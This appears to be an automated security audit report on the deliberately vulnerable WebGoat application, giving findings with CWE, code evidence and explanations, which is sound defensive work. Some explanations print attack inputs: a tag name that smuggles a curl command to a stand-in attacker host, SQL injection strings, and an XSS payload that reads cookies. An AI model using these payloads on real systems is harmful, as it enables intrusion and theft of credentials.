
## .github/workflows/build.yml

### [LOW] GitHub Actions dependencies referenced by mutable tags
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-494
- **Evidence**:
```
-   uses: actions/checkout@v7
-   uses: actions/setup-python@v7
-   uses: pre-commit/action@v3.0.1
-   uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: The workflow references GitHub Actions by mutable tag names. If an attacker compromises the upstream action repository or a tag is moved to a malicious commit, the workflow will execute arbitrary attacker-controlled code in the CI runner with the permissions of `GITHUB_TOKEN`. Actions should be pinned to a full commit SHA to ensure integrity.

### [LOW] Missing least-privilege permissions for GITHUB_TOKEN
- **File**: `.github/workflows/build.yml:13`
- **CWE**: CWE-732
- **Evidence**:
```
name: "Main / Pull requests build"
on:
    pull_request:
...
jobs:
    pre-commit:
```
- **Explanation**: The workflow does not define a `permissions` block, so `GITHUB_TOKEN` uses the repository default (typically read/write). If any pre-commit hook or Maven plugin is malicious or compromised, it can use the token to push code, modify pull requests, or perform other write actions. The workflow should restrict permissions to the minimum required, e.g., `permissions: contents: read`.

## .github/workflows/release.yml

### [HIGH] OS Command Injection via unsanitized Git tag name in release workflow
- **File**: `.github/workflows/release.yml:26`
- **CWE**: CWE-78
- **Evidence**:
```
    - name: "Set labels for ${{ github.ref }}"
      run: |
        echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
        WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
        echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
...
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow triggers on any tag matching `v*`. The tag name (`github.ref_name`) is interpolated directly into the `run` shell script without quoting or validation. A malicious tag name such as `v1;curl http://attacker.example/$(id)` causes the shell to execute arbitrary commands when the `WEBGOAT_MAVEN_VERSION` assignment is evaluated (line 26) and again when the Maven version is set (line 30). An attacker who can push a tag to the repository (or who compromises an account with write access) can execute arbitrary code in the GitHub-hosted runner. This runner has access to `GITHUB_TOKEN` with `contents: write` and Docker Hub credentials, allowing the attacker to tamper with releases, push malicious Docker images, and exfiltrate secrets. The same unsanitized `github.ref_name` is also used in the `new_version` job's commit message and PR title, extending the injection surface.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Use of known vulnerable component (XStream deserialization RCE)
- **File**: `pom.xml:112,333-336`
- **CWE**: CWE-1104
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 is pinned both in `dependencyManagement` and as a runtime dependency. This version is affected by multiple publicly known deserialization RCE vulnerabilities (e.g., CVE-2013-7285, CVE-2020-26217). Any WebGoat endpoint or lesson that passes user-controlled XML to `XStream.fromXML()` can be exploited with a crafted XML payload to execute arbitrary code. Even if no direct call is visible in this POM, the vulnerable library is on the runtime classpath, making this a concrete vulnerable-dependency weakness. Upgrade to a patched XStream version (>= 1.4.20) or remove the dependency.

### [LOW] Cleartext transport by default (TLS disabled)
- **File**: `pom.xml:105`
- **CWE**: CWE-319
- **Evidence**:
```
<webgoat.sslenabled>false</webgoat.sslenabled>
```
- **Explanation**: The Maven configuration defaults `webgoat.sslenabled` to `false` and propagates it as `WEBGOAT_SSLENABLED` to the forked server (lines 524 and 783). Running WebGoat with the default profile therefore serves all traffic over plaintext HTTP, allowing a network attacker to sniff login credentials and session cookies. Enable TLS (`webgoat.sslenabled=true` with a configured keystore) or terminate TLS at a reverse proxy.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure Deserialization leading to OS command execution via `readObject`
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();

  if (requestedExecutionTime != null
      && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
          || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
    throw new IllegalArgumentException("outdated");
  }

  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
      ...
    }
  }
}
```
- **Explanation**: An attacker who can supply a serialized `VulnerableTaskHolder` object to any `ObjectInputStream` in the application controls both `taskAction` and `requestedExecutionTime`. By setting `requestedExecutionTime` to `null` or a recent timestamp, the time check is bypassed. Then `readObject` calls `Runtime.getRuntime().exec(taskAction)` whenever the string starts with `sleep` or `ping` and is shorter than 22 characters. This allows an attacker to execute `ping` against arbitrary hosts/options (network scanning/SSRF) or `sleep` for long durations (denial of service). More importantly, this is a dangerous deserialization gadget: any untrusted serialized data processed by the application can trigger OS command execution through this class. The class should never be deserialized from untrusted input, and `readObject` must not perform side-effecting command execution.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

### [HIGH] Path traversal / arbitrary classpath resource read in Thymeleaf template resolver
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:86`
- **CWE**: CWE-22
- **Evidence**:
```java
try (var is =
    resourceLoader.getResource("classpath:" + resourceName).getInputStream()) {
  return new StringTemplateResource(
      new String(is.readAllBytes(), StandardCharsets.UTF_8));
} catch (IOException e) {
  return null;
}
```
- **Explanation**: The custom `lessonThymeleafTemplateResolver` builds a classpath resource directly from Thymeleaf's `resourceName` without validating that it stays under the intended `/lessons/` directory. Thymeleaf's `resourceName` is derived from the template/view name, which can be influenced by user-controlled input in Spring MVC (for example, a controller returning a request-controlled view name or a template using a dynamic `th:include`). By supplying a value such as `../application.yml`, `application.yml`, or another classpath resource name, an attacker can make the resolver read arbitrary files from the application classpath, including configuration files, credentials, and source code. The resolver should restrict template names to a safe prefix and reject path traversal sequences.

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Plaintext password handling via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The application exposes `NoOpPasswordEncoder` as its `PasswordEncoder`. This encoder performs no hashing or salting, so any password processed through it is stored or compared in plaintext. An attacker who obtains the user database (or logs containing credentials) can directly read all passwords. It also provides no protection against offline password cracking.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Cross-Site Request Forgery protection is disabled for the entire application. Any authenticated state-changing endpoint can be invoked by an attacker’s website through an auto-submitted form, image request, or `fetch` request while the victim has an active session. Because the victim’s browser automatically sends the session cookie, the forged request is accepted as legitimate. This can allow an attacker to modify user data, submit lessons, change settings, or perform other actions on behalf of the victim.

### [MEDIUM] Unauthenticated access to Actuator endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```java
"/actuator/**")
.permitAll()
```
- **Explanation**: All Spring Boot Actuator endpoints are whitelisted without authentication. If sensitive actuator endpoints are enabled (for example `env`, `configprops`, `heapdump`, `loggers`, or `mappings`), an unauthenticated attacker can read configuration values, environment variables, heap dumps, or modify logging levels. Even the default `health` and `info` endpoints expose internal application information that should not be publicly available.

### [MEDIUM] Unauthenticated write access to the mail endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-862
- **Evidence**:
```java
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: The `POST /mail` endpoint is made fully public with no authentication or authorization. Any remote attacker can send forged mail messages to the mailbox without a session. This can be abused to spoof lesson mail, inject phishing content into a user’s mailbox, or fill mailboxes with unwanted messages, potentially interfering with the application’s intended functionality.

### [LOW] Security headers disabled globally
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Spring Security’s default security headers (including `X-Frame-Options`, `Content-Security-Policy`, `X-Content-Type-Options`, and `Strict-Transport-Security`) are disabled for the whole application. This makes the application more susceptible to clickjacking, MIME-sniffing attacks, and weakens transport security. It is a concrete security misconfiguration even if additional protections exist elsewhere.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization on DELETE /mail allows any user to delete all mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862 Missing Authorization
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
    mailboxRepository.deleteAll();
}
```
- **Explanation**: The `DELETE /mail` endpoint performs no authentication or authorization check and calls `mailboxRepository.deleteAll()`, which deletes every mailbox entry in the database. Any caller who can reach the endpoint can wipe all users' mailbox data, causing a complete loss of data and denial of service for the entire application.

### [MEDIUM] Missing authorization on POST /mail allows forging emails to arbitrary recipients
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862 Missing Authorization
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint trusts the entire `Email` object from the request body and persists it without verifying that the authenticated user is authorized to send mail or that the `recipient`/`sender` fields are server-controlled. An attacker can submit JSON with an arbitrary `recipient`, `sender`, `title`, and `contents`, causing forged or phishing emails to appear in another user's mailbox. If the mailbox view renders contents without proper escaping, this can also lead to stored XSS. At minimum, it enables mailbox spoofing and content injection.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] Account takeover by registering an existing username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:47`
- **CWE**: CWE-287
- **Evidence**:
```java
var userAlreadyExists = userRepository.existsByUsername(username);
var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: `addUser()` checks whether the username already exists, but it still calls `save()` unconditionally. For an existing username, Spring Data JPA performs an update, overwriting the stored password with the attacker-supplied password. The `if (!userAlreadyExists)` block only guards lesson initialization and welcome email creation; it does not prevent the password overwrite. An attacker can therefore register any existing username, set a new password, and log in as that user, resulting in full account takeover.

### [HIGH] SQL injection in CREATE SCHEMA via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a SQL DDL statement without escaping or parameterization. A username such as `foo" authorization sa --` breaks out of the quoted identifier and changes the `authorization` clause, commenting out the rest of the statement. Depending on the HSQLDB driver configuration, stacked SQL statements may also be executed. This allows an attacker to manipulate database objects, change schema ownership, or execute arbitrary SQL if multi-statement execution is enabled.

### [MEDIUM] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```java
userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are stored as-is using `NoOpPasswordEncoder`, as acknowledged in the code comment. If the database is compromised or exposed, all user passwords are readable in plaintext. Password storage should use a strong, salted, one-way hash (e.g., BCrypt) rather than storing plaintext credentials.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication Bypass in Security Question Verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  return true;
}
```
- **Explanation**: The verification only rejects a submitted answer when the corresponding key is present and the value is wrong. It never requires both `secQuestion0` and `secQuestion1` to be present. The size check is trivially satisfied with any two key/value pairs. An attacker can call `verifyAccount` with `{"foo":"bar","baz":"qux"}` (or with only one correct answer plus an arbitrary key) and the method returns `true`, bypassing the security-question authentication. The `userId` parameter is also ignored, so the result is not bound to the account being verified. This allows full account-verification bypass and potential account takeover.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query allows authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although the code uses `PreparedStatement`, it concatenates user-controlled input directly into the SQL query string instead of using bind parameters. The `username_login` is checked to equal `Larry`, so the injectable parameter is `password_login`. An attacker can submit a password such as `' OR '1'='1` which turns the query into:
```sql
select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'
```
This makes the `WHERE` condition always true, so `resultSet.next()` returns a row and the endpoint returns `success`, bypassing the password check and revealing the challenge flag. The same flaw could enable blind SQL injection against the underlying database. The fix is to use `PreparedStatement` placeholders (`?`) for both `username_login` and `password_login`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java



## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [LOW] Use of broken cryptographic hash (MD5) for secret hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The `/crypto/hashing/md5` endpoint returns an MD5 digest of a secret chosen from a small, hardcoded list of five values. MD5 is a fast, cryptographically broken hash, and the plaintext space is trivially small. An attacker can recover the secret by computing MD5 over each candidate and comparing it to the returned hash, or by using rainbow tables. This is a concrete cryptographic weakness: if this pattern were used for passwords or tokens in a real application, it would enable offline brute-force and hash-reuse attacks. In this lesson context, it directly exposes the challenge secret.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Exposure of RSA Private Key
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:49`
- **CWE**: CWE-200
- **Evidence**:
```
    @RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
    @ResponseBody
    public String getPrivateKey(HttpServletRequest request)
        throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

      String privateKey = (String) request.getSession().getAttribute("privateKeyString");
      if (privateKey == null) {
        KeyPair keyPair = CryptoUtil.generateKeyPair();
        privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
        request.getSession().setAttribute("privateKeyString", privateKey);
        request.getSession().setAttribute("keyPair", keyPair);
      }
      return privateKey;
    }
```
- **Explanation**: An attacker can call `/crypto/signing/getprivate` to retrieve the session's RSA private key in PEM format. With the private key, the attacker can create valid signatures for any message, including the `modulus` accepted by `/crypto/signing/verify`, completely bypassing the signature verification. Exposing the private key to the client is a critical cryptographic secret disclosure.

### [LOW] Log Injection via Unsanitized Modulus
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:66`
- **CWE**: CWE-117
- **Evidence**:
```
      log.warn("modulus {} incorrect", modulus);
```
- **Explanation**: The `modulus` request parameter is user-controlled and written to the application log without sanitization. An attacker can include CRLF characters (e.g., `%0d%0a`) in the `modulus` value to inject forged log entries, potentially misleading log-based monitoring or forensic analysis.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure Deserialization of User-Controlled Data
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is base64-decoded and passed directly to `ObjectInputStream.readObject()` without any allowlist or integrity check. An attacker fully controls the serialized byte stream, so `readObject()` will instantiate arbitrary classes on the classpath and invoke their `readObject()`/`readResolve()` methods during deserialization. This is a classic Java deserialization vulnerability and can be exploited with a gadget chain to achieve remote code execution. The subsequent `instanceof VulnerableTaskHolder` check happens only after the object has already been deserialized, so it does not prevent the attack.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable Session Identifier Enables Session Hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:30`
- **CWE**: CWE-330
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated from a sequential counter (`++id`) and a millisecond timestamp, making them predictable. An attacker can call `authenticate(null)` or send an empty ID to receive a generated ID, which reveals the current counter value and timestamp. Because `authenticate()` treats any ID present in `sessions` as authenticated, the attacker can then enumerate nearby counter values and timestamps to guess a valid session ID. `authorizedUserAutoLogin()` periodically inserts generated IDs into `sessions`, so a guessed ID can match a real session and grant the attacker an authenticated session, leading to session hijacking and authentication bypass.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] IDOR – Missing Authorization on Profile Update
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
UserProfile currentUserProfile = new UserProfile(userId);
if (userSubmittedProfile.getUserId() != null
    && !userSubmittedProfile.getUserId().equals(authUserId)) {
  // let's get this started ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  // we will persist in the session object for now in case we want to refer back or use it later
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint trusts the `userId` path variable and constructs a `UserProfile` for that user without verifying that the authenticated session user is authorized to modify that profile. The only check performed is that the submitted profile’s `userId` differs from the authenticated user’s ID, which actually enables the attack: an attacker can submit a JSON body with another user’s ID and set arbitrary `color` and `role` values for that victim profile. This allows any authenticated user to modify other users’ profiles and escalate privileges by assigning a lower/administrative role value. The fix is to enforce an authorization check ensuring the authenticated user may only edit their own profile unless explicitly granted permission.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) in profile view endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49-58`
- **CWE**: CWE-639
- **Evidence**:
```
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The endpoint takes `userId` directly from the URL path and uses it to instantiate `UserProfile` without verifying that the authenticated user is authorized to access that profile. The only check is that the requested ID differs from the session user's ID, which is not an access control check. An attacker authenticated as `tom` can request `/IDOR/profile/2342388` and receive another user's profile data. This is a horizontal privilege escalation / IDOR vulnerability leading to unauthorized disclosure of sensitive profile information.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded JWT signing key and user password
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The JWT HMAC secret and the Jerry account password are embedded in the source code. Anyone with access to the source or a decompiled artifact can forge valid JWTs with arbitrary claims (e.g., `user=Tom`) and pass the `/JWT/refresh/checkout` endpoint, or authenticate as Jerry. This is a complete authentication bypass.

### [HIGH] Refresh token endpoint trusts user-controlled access token and does not bind refresh tokens to a user
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:120-133`
- **CWE**: CWE-287
- **Evidence**:
```
Jwt<Header, Claims> jwt =
    Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
user = (String) jwt.getBody().get("user");
refreshToken = (String) json.get("refresh_token");
} catch (ExpiredJwtException e) {
user = (String) e.getClaims().get("user");
refreshToken = (String) json.get("refresh_token");
}
...
} else if (validRefreshTokens.contains(refreshToken)) {
validRefreshTokens.remove(refreshToken);
return ok(createNewTokens(user));
```
- **Explanation**: The `/JWT/refresh/newToken` endpoint takes the username from the (possibly expired) access token and only checks that the refresh token exists in a global list. It never verifies that the refresh token was issued to that same user. An attacker who has any valid refresh token (e.g., their own) and an expired access token for another user can obtain a fresh access token for that victim, leading to account impersonation.

### [MEDIUM] Refresh tokens generated with a non-cryptographic random generator
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-330
- **Evidence**:
```
String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic()` uses `java.util.Random`, not `SecureRandom`. Refresh tokens are security-sensitive bearer credentials. An attacker who can observe a sequence of generated tokens may be able to predict future tokens and hijack other users’ sessions.

### [MEDIUM] JWT access tokens are issued without an expiration time
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613
- **Evidence**:
```
String token =
    Jwts.builder()
        .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The JWT builder never calls `setExpiration`, so the issued access token remains valid indefinitely. A stolen access token can be replayed forever. The `setIssuedAt` value is also incorrect (`TimeUnit.DAYS.toDays(10)` is 10 ms, not 10 days), but the missing `exp` claim is the core security weakness.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded/predictable JWT signing secret enables token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:37-38`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The JWT HS256 signing secret is derived from a public, hardcoded list of only five dictionary words. An attacker can obtain any token from `/JWT/secret/gettoken`, base64-encode each of the five known words, and offline brute-force the actual `JWT_SECRET` by checking which one validates the token signature. Once the secret is recovered, the attacker can forge a new JWT containing all required claims (`iss`, `iat`, `exp`, `aud`, `sub`, `username`, `Email`, `Role`) with `username` set to `WebGoat`. The server will accept the forged token and return a successful attack result. In a real application this would allow complete authentication bypass and arbitrary JWT forgery.


## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT HMAC signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC key used to sign and verify JWTs is hardcoded in the source code and derived from the trivial string `"victory"`. An attacker can extract this key from the source or decompiled class, or simply brute-force it, and forge arbitrary JWTs. Because `resetVotes` trusts the `admin` claim, a forged token with `admin: true` allows the attacker to reset votes. Forged `user` claims also bypass the checks in `getVotes` and `vote`. This results in full authentication and authorization bypass for the JWT-protected endpoints.

### [MEDIUM] Sensitive authentication cookie missing HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The JWT is stored in a cookie without the `HttpOnly` or `Secure` attributes. Any XSS vulnerability in the application can steal the token via `document.cookie`, and the cookie is also transmitted over plain HTTP, allowing network attackers to capture it. This enables authentication token theft and session hijacking.

### [LOW] Username whitelist bypass via String.contains
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```
if (validUsers.contains(user)) {
...
if ("Guest".equals(user) || !validUsers.contains(user)) {
...
if (!validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is a single string `"TomJerrySylvester"`, and `String.contains` performs substring matching instead of exact membership. An attacker can supply `user=` (empty string) or values such as `TomJerry` to the login endpoint and receive a valid JWT. The same flawed check later accepts these tokens as valid users, allowing unauthorized users to access user-level views and vote. Impact is limited because the login endpoint is unauthenticated, but the authorization check is still incorrect.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection in JWT `kid` header allows signature verification bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value from the attacker-controlled JWT header is concatenated directly into a SQL query. An attacker can inject SQL through the `kid` header, for example `' UNION SELECT '<base64-encoded-attacker-key>' --`, causing the resolver to return an attacker-chosen signing key. The attacker then signs a forged JWT with that key and sets the `username` claim to `Tom`, bypassing the JWT signature verification and completing the protected action. The same injection can also be used to extract arbitrary data from the database or leak information through the SQL exception message returned to the user. The fix is to use a parameterized query, e.g. `PreparedStatement` with `?` for the `kid` value.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [HIGH] Insertion of Sensitive Information into Log File (CWE-532)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The generated administrator password is written to the application log. Base64 is only an encoding, not encryption, so anyone with read access to the log file can decode the value and obtain the plaintext password. An attacker who can view the logs can then call `/LogSpoofing/log-bleeding` with `username=Admin` and the recovered password, bypassing the authentication check and completing the protected action.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized `username` output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:31`
- **CWE**: CWE-79
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
    return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
    return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The `username` request parameter is reflected into the `AttackResult` output after only replacing newlines and blocking `<p>`/`<div>`. An attacker can submit `username=<br/><script>alert(document.cookie)</script>admin` to satisfy the success condition and have the payload rendered as HTML by the WebGoat frontend. This enables arbitrary JavaScript execution in the victim's browser, potentially leading to session hijacking, credential theft, or other client-side attacks.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Use of weak password hashing with static salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916
- **Evidence**:
```
protected String genUserHash(String username, String password, String passwordSalt)
    throws Exception {
  MessageDigest md = MessageDigest.getInstance("SHA-256");
  // salting is good, but static & too predictable ... short too for a salt
  String salted = password + passwordSalt + username;
  byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
  return Base64.getEncoder().encodeToString(hash);
}
```
- **Explanation**: The password-derived value is produced with a single fast SHA-256 round and a static, short salt. SHA-256 is not designed for password storage, so an attacker who obtains `userHash` (for example through the missing access control this lesson is built around) can perform high-speed offline dictionary or brute-force attacks to recover the password. The code should use an adaptive, salted password hashing algorithm such as PBKDF2, bcrypt, scrypt, or Argon2.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

